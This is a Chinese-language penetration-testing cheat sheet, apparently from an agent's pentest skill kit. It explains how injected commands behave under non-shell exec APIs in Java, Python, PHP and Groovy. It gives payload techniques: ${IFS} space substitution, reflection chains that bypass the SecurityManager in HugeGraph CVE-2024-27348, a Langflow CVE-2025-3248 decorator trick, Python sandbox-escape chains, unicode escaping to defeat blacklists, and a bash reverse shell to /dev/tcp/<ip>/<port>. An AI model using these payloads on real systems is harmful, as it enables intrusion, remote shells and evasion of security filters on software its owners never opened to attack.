> 来源: skills/pentest-kit/references/noshell-exec-semantics.md（2026-11-17 迁入 deskb 知识通道）
> 检索: `deskb.py doc 无shell执行语义`

# 无 shell 执行语义速查(实战沉淀)
背景:注入点常把命令字符串直接喂给 exec 族 API(不经 shell),管道/重定向/空格语义全变。先弄清落在哪个语义,再写载荷。

## Java Runtime.exec(String) / ProcessBuilder(String)
- **按空白分词成 argv,无 shell**:`>` `|` `;` `&&` 全是字面量
- 空格难题解法:`sh -c <一整段无空格串>` 起步;段内空格用 `${IFS}`(sh 展开)、多语句用 `;` 串联(整个作为 -c 的单个参数,前提无字面空格)
- 重定向写文件:`id>/tmp/x`(在 -c 字符串内 shell 语义生效)
- "按函数名+元数解析"的注入(JXPath/HQL/EL):**只有匹配签名的方法能调**(`exec(rt,'id')` 1 参=Runtime.exec(String) ✓;3 参无此签名 → "No such attribute")
- 沙箱绕过反射链(HugeGraph 实测):改线程名(SecurityManager 只查 gremlin-server-exec/task-worker 前缀)→ `Class.forName("java.lang.ProcessBuilder")` → `Arrays.asList("bash","-c",cmd)` → `start()`;**末表达式 `org.apache.commons.io.IOUtils.toString(p.getInputStream())` 直接回显到响应**

## Python
- `os.system`/`os.popen` 经 /bin/sh:管道重定向可用
- `subprocess.run([...])` 无 shell,argv 语义同 Java;要 shell 显式 shell=True
- 受限环境:dunder 链 `__class__.__base__.__subclasses__()` 找 `os._wrap_close` → `__init__.__globals__`(详见 pocs/sandbox-escapes.md)

## PHP
- `system()/exec()/shell_exec()` 经 /bin/sh -c:管道重定向可用
- `pcntl_exec` 无 shell

## Groovy(OFBiz / Langflow / Jenkins 脚本点)
- `'cmd'.execute()` = Runtime.exec(String) 语义,**无 shell**:复合命令/管道/重定向**静默失败**(stdout 空、无报错)——这是最大坑
- 复合命令必须列表形式:`['bash','-c','id; cat /flag'].execute().text`(`.text` 取 stdout)
- 装饰器/默认参数在类定义期即执行:Langflow CVE-2025-3248 用 `@exec('…')\ndef foo():\n pass`
- 反射链绕 SecurityManager(HugeGraph CVE-2024-27348):改线程名(检查只认特定前缀)→ `Class.forName("java.lang.ProcessBuilder")` → `Arrays.asList("bash","-c",cmd)` → `start()`;末表达式 `IOUtils.toString(p.getInputStream())` 直接回显
- 参数黑名单过滤器(如某实例报 "Not executed for security reason"):**全量 `\uXXXX` 转义**——Groovy/Java lexer 在语法分析前还原转义,HTTP 层黑名单匹配失效

## 通用
- 优先找"能起 `sh -c` 的路径"而不是适应无 shell;反弹 `bash -i>&/dev/tcp/<ip>/<port> 0>&1`、base64 一段式
- 空格替代:`${IFS}`、`$IFS$9`、`<`、tab(部分分词只认空格)
- 各框架 EL/OGNL/SpEL/Groovy 均可 `Runtime.getRuntime()`,注意沙箱白名单与反射绕法
